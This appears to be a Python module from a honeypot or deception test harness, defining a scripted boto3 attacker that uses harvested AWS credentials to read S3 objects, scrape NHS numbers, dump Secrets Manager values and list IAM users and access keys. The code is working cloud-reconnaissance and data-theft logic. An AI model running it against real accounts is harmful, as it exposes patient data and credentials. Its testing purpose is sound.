"""A scripted boto3 attacker that has pivoted from the web labyrinth to the
cloud: it holds AWS credentials (harvested from the hospital twin's .env) and an
endpoint, and sweeps the account the way a real cloud-recon tool would.

It does not know which account it is in. Pointed at the twin it drains bait;
pointed at the locked-down real account it should come away with nothing.
"""
import gzip
import json
import re

NHS_RE = re.compile(r"\b\d{3} \d{3} \d{4}\b")


class CloudAttacker:
    name = "cloud_recon"

    def __init__(self, s3=None, sts=None, sm=None, iam=None):
        self.s3, self.sts, self.sm, self.iam = s3, sts, sm, iam
        self.report = {"identity": None, "buckets": [], "objects_read": [], "secrets": [],
                       "iam_users": [], "access_keys": [], "nhs_numbers": [], "errors": []}

    def _try(self, label, fn):
        try:
            return fn()
        except Exception as e:
            self.report["errors"].append(f"{label}: {type(e).__name__}")
            return None

    def run(self):
        r = self.report
        who = self._try("sts", lambda: self.sts.get_caller_identity())
        if who:
            r["identity"] = {"Account": who.get("Account"), "Arn": who.get("Arn")}
        # S3 sweep
        bl = self._try("s3.list_buckets", lambda: self.s3.list_buckets()) or {}
        for b in bl.get("Buckets", []):
            name = b["Name"]
            r["buckets"].append(name)
            objs = self._try(f"list:{name}", lambda: self.s3.list_objects_v2(Bucket=name)) or {}
            for o in objs.get("Contents", [])[:120]:
                key = o["Key"]
                body = self._try(f"get:{name}/{key}", lambda: self.s3.get_object(Bucket=name, Key=key)["Body"].read())
                if body is None:
                    continue
                r["objects_read"].append(f"{name}/{key}")
                if key.endswith(".gz"):
                    try:
                        body = gzip.decompress(body)
                    except Exception:
                        pass
                text = body.decode("utf-8", "replace")
                r["nhs_numbers"] += NHS_RE.findall(text)
        # Secrets Manager
        sl = self._try("sm.list_secrets", lambda: self.sm.list_secrets()) or {}
        for s in sl.get("SecretList", []):
            val = self._try(f"getsecret:{s['Name']}", lambda: self.sm.get_secret_value(SecretId=s["Name"]).get("SecretString"))
            r["secrets"].append({"name": s["Name"], "value": val})
        # IAM
        ul = self._try("iam.list_users", lambda: self.iam.list_users()) or {}
        for u in ul.get("Users", []):
            r["iam_users"].append(u["UserName"])
            ak = self._try(f"keys:{u['UserName']}", lambda: self.iam.list_access_keys(UserName=u["UserName"])) or {}
            for k in ak.get("AccessKeyMetadata", []):
                r["access_keys"].append(k["AccessKeyId"])
        r["nhs_numbers"] = sorted(set(r["nhs_numbers"]))
        return r
